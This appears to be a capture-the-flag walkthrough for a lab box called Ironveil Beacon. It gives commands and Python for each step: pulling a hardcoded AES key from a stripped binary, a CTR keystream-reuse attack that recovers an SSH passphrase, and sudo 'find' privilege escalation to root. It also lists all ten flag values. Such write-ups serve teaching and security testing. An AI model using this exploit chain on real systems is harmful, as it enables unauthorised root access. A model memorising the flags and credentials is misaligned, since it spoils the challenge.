# Ironveil Systems -- Beacon: live-platform walkthrough

Verified 2026-12-17 against a real instance provisioned through
`ctf-orchestrator`'s own `/instances` API (docker backend), with a
throwaway `team_secret`. No bugs found -- every one of the 10 flags
works end to end over the real network, confirmed via two independent
genuine attacks for Flag 4/5 (static key extraction, then a separate
keystream-reuse recovery that never touches the key at all).

## Verified chain

```
docker build -t ctf-boxes/ironveil-master-beacon:latest -f docker/Dockerfile .
docker run -d -e CTF_SECRET=<team_secret> -p 7424:7424 -p 22:22 ctf-boxes/ironveil-master-beacon:latest
```

**Flags 1, 3** -- plain recon:
```
connect -> banner: Recon flag: HLC{c99c987e4b}
STATUS            -> Flag: HLC{8640da733c}
```

**Flag 4** -- real static key extraction. `beacond` is AES-128-CTR
with a key and IV both compiled in as fixed `.rodata` constants.
`scp` the stripped binary off the box, locate the
`EVP_EncryptInit_ex` call in its disassembly, and read the 16-byte
key/IV straight out of `.rodata` (no symbols needed beyond the PLT
entry name, which `strip` doesn't remove):
```
scp svc_beacon@<host>:/opt/beacond ./beacond   # password below
python3 scripts/extract_key_iv.py ./beacond
# -> KEY: 4a2e916b00d3771c885f0a63ee12ab39
submit: DIAG 4a2e916b00d3771c885f0a63ee12ab39
# -> KEY CONFIRMED, Flag: HLC{e65d9586a4}
```

**Flag 5** -- real CTR keystream-reuse attack, independent of Flag 4
(no key value used here at all). `beacond` re-inits the cipher from
the *same* key+nonce for every message, so XOR-ing two ciphertexts
produced under that identical keystream cancels the keystream out:
```python
# FETCH the secret ciphertext + its length
# RELAY a known plaintext ("A" * len) -> get its ciphertext
keystream = bytes(a ^ b for a, b in zip(relay_ct, known_pt))
recovered = bytes(a ^ b for a, b in zip(secret_ct, keystream))
# -> BEACON OPS CHANNEL
#    Operator: svc_beacon  Passphrase: Nonce-Reuse-9@
#    Flag: HLC{e43899c787}
```
(The recovered passphrase matches the fixed `SVC_PASSWORD` baked into
`docker/entrypoint.sh` -- confirms the attack recovers the real
operational credential, not a decoy.)

**Flag 2** -- `strings` on the stripped binary, via the SSH foothold:
```
ssh svc_beacon@<host>   # password: Nonce-Reuse-9@
strings /opt/beacond | grep HLC   # -> HLC{1ad9c63357}
```

**Flags 6, 7** -- plain files in the service account's home:
```
cat user.txt    # HLC{e242e5010f}
cat notes.txt   # states Flag 7 directly: HLC{d8e79e23d1}
                # also discloses: passwordless sudo on /usr/bin/find
```

**Flags 8, 9, 10** -- GTFOBins `find` privilege escalation to root:
```
sudo find /var/log/beacon_ops.log -exec cat {} \;     # HLC{5ca5866b71}
sudo find /root/audit_notes.txt -exec cat {} \;        # HLC{51c3198524}
sudo find /root/root.txt -exec cat {} \;               # HLC{5f4c338c61}
```

All 10 values were cross-checked against
`HMAC-SHA256(team_secret, f"{box_id}:{n}").hexdigest()[:10]` computed
independently in Python -- exact match for every flag, confirming
these validate correctly against the real platform's
`ctf-platform/app/flags.py:expected_flag()`.
